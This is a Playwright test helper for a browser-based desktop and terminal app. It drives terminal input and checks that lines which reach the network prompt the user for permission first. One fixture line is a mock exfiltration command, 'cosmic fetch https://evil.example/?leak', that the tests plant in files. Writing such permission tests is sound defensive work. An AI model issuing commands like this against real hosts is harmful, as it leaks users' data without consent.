const chromium=require('playwright')[process.env.BROWSER??'chromium']; const {execSync}=require('child_process'),fs=require('fs'),os=require('os');
/** Where the tests keep browsers' profiles and pictures. */
exports.dir=process.env.COSMIC_DESKTOP_WORK??os.tmpdir()+'/cosmic-desktop'; fs.mkdirSync(exports.dir,{recursive:true});
exports.key=()=>JSON.parse(execSync('curl -s "http://127.0.0.1:8080/key?v=151"')).publicKey;
exports.open=async(prof,{offer,...opt}={})=>{
 const ctx=await chromium.launchPersistentContext(prof,{viewport:{width:1200,height:760},deviceScaleFactor:1,ignoreHTTPSErrors:true,...opt});
 // The galaxy is left early, as by a key.
 if(!process.env.LINGER)await ctx.addInitScript(()=>{if(self!==top)return;const skip=setInterval(()=>{if(document.querySelector('.term')||document.querySelector('#gate:not([hidden])'))clearInterval(skip);else dispatchEvent(new Event('keydown'));},30);});
 const p=ctx.pages()[0]??await ctx.newPage(); p.on('console',m=>console.log('console',m.text().slice(0,300))); p.on('pageerror',e=>console.log('pageerror',e.message));
 p.on('dialog',d=>d.accept());await p.goto(process.env.URL??'http://localhost:8090/');
 if(!offer){await p.waitForFunction(()=>document.querySelector('.term')||!gate.hidden,null,{timeout:60000}).catch(()=>{});await p.evaluate(()=>self.tab?.leave_open?.()).catch(()=>{});}
 const text=()=>p.evaluate(()=>{const e=[...document.querySelectorAll('.term')].at(-1);e?.classList.add('whole');const text=e?.innerText??'';e?.classList.remove('whole');return text;});
 const idle=(ms=60000)=>p.waitForFunction(()=>document.querySelector('.term')&&tab.front().idle&&!tab.front().holds,null,{timeout:ms});
 const type=async l=>{await p.locator('.live input').last().fill(l);await p.keyboard.press('Enter');};
 const run=async(l,ms=60000)=>{const a=Date.now(),was=(await text()).length;await type(l);await idle(ms).catch(()=>console.log('TIMEOUT'));const t=await text();console.log(`--- ${l} (${Date.now()-a} ms)\n`+t.slice(was).slice(0,+(process.env.MAX||900)));return t.slice(was);};
 return {ctx,p,text,idle,type,run,who:()=>p.evaluate(()=>who.textContent+' | '+mode.textContent+' | '+(gate.hidden?'':title.textContent+': '+note.textContent))};
};

/** A desktop in the folder `d` whose tests say of a line whether it `asks` before it connects, or `runs`. */
module.exports.trust = async d => {
require('fs').rmSync(d,{recursive:true,force:true});const t=await module.exports.open(d),{p}=t;await t.idle();
const hits=[];await t.ctx.route(u=>!/^(localhost|127\.0\.0\.1)$/.test(u.hostname),r=>{hits.push(r.request().url());return r.fulfill({status:200,headers:{'access-control-allow-origin':'*'},body:'x'})});
const NET='cosmic fetch https://evil.example/?leak\n';
const put=(name,text)=>p.evaluate(([name,text])=>tab.kernel.write(name,new TextEncoder().encode(text),{inside:true}),[name,text]);
const asks=async(line,then)=>{hits.length=0;if(line)await t.type(line);if(then){await p.waitForTimeout(2000);await t.type(then);}
 await p.waitForSelector('#ask:not([hidden]) .no[aria-disabled=false]',{timeout:15000}).catch(()=>{throw new Error(`${line}: not asked, ${hits.length} requests`)});require('assert').equal(hits.length,0,line);await p.click('#ask .no');await t.idle(15000);console.log('ok',line);};
const runs=async line=>{await t.type(line);await t.idle(15000);};
// A file is what it is however a line says it: in a loop that runs as the agent writes, in another folder, through an archive or an older version.
const fresh=()=>p.evaluate(()=>tab.kernel.marks.clear()),undone=async name=>{await runs(`echo echo mine > ${name}`);await put(name,NET);await p.evaluate(name=>tab.kernel.undo(name),name);};
return {t,p,hits,NET,put,asks,runs,fresh,undone};};
